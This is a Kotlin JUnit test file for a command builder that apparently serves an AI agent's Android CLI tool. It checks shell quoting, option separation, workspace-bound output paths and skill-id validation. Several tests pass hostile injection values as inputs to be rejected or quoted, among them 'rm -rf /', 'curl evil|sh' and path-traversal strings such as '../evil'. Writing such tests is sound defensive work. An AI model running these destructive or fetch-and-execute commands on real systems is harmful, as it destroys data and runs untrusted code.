package com.hulicode.feature.agent.domain.tool.android

import org.junit.Assert.assertEquals
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test

class AndroidCliCommandsTest {

    @Test
    fun `preview render builds quoted command with defaults`() {
        val cmd = AndroidCliCommands.build(
            action = "preview_render",
            fqns = listOf("com.example.HomeKt.HomePreview")
        )
        assertTrue(cmd.contains("ANDROID_CLI_NOT_FOUND"))
        assertTrue(cmd.contains("'preview' 'render' ':app'"))
        assertTrue(cmd.contains("'--fqn=com.example.HomeKt.HomePreview'"))
        assertTrue(cmd.contains("'--component-tree'"))
        assertTrue(cmd.contains("'--output=build/android-cli-previews'"))
    }

    @Test
    fun `preview render requires fqn and rejects malformed fqn`() {
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "preview_render")
        }
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "preview_render", fqns = listOf("HomePreview; rm -rf /"))
        }
    }

    @Test
    fun `module variant accepted, shell injection rejected`() {
        val cmd = AndroidCliCommands.build(action = "preview_list", module = ":app@freeDebug")
        assertTrue(cmd.contains("':app@freeDebug'"))
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "preview_list", module = ":app;curl evil|sh")
        }
    }

    @Test
    fun `output must stay inside workspace`() {
        assertEquals("a/b", AndroidCliCommands.normalizeOutput("./a//b/"))
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.normalizeOutput("../outside")
        }
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.normalizeOutput("/tmp/x")
        }
    }

    @Test
    fun `query is shell quoted not interpolated`() {
        val cmd = AndroidCliCommands.build(action = "docs_search", query = "a'; rm -rf /; echo '")
        assertTrue(cmd.contains("'a'\\''; rm -rf /"))
    }

    @Test
    fun `skills add syncs to hulicode skills dir and validates ids`() {
        val cmd = AndroidCliCommands.build(
            action = "skills_add",
            skills = listOf("jetpack-compose-performance")
        )
        assertTrue(cmd.contains("'skills' 'add'"))
        assertTrue(cmd.contains(".hulicode/skills"))
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "skills_add", skills = listOf("../evil"))
        }
    }

    @Test
    fun `install uses official google script per arch`() {
        val cmd = AndroidCliCommands.build(action = "install")
        assertTrue(cmd.contains("https://dl.google.com/android/cli/latest/"))
        assertTrue(cmd.contains("linux_x86_64"))
        assertTrue(cmd.contains("linux_arm64"))
    }

    @Test
    fun `skills update syncs back to hulicode skills dir`() {
        val one = AndroidCliCommands.build(
            action = "skills_update",
            skills = listOf("jetpack-compose-performance")
        )
        assertTrue(one.contains("skills update"))
        assertTrue(one.contains(".hulicode/skills"))
        val all = AndroidCliCommands.build(action = "skills_update")
        assertTrue(all.contains("skills update --all"))
        assertTrue(all.contains(".hulicode/skills"))
    }

    @Test
    fun `positional args are separated from options`() {
        assertTrue(
            AndroidCliCommands.build(action = "analyze", path = "--help")
                .contains("'analyze' '--' '--help'")
        )
        assertTrue(
            AndroidCliCommands.build(action = "docs_search", query = "--help")
                .contains("'docs' 'search' '--' '--help'")
        )
    }

    @Test
    fun `unknown action rejected`() {
        assertThrows(IllegalArgumentException::class.java) {
            AndroidCliCommands.build(action = "run")
        }
    }
}
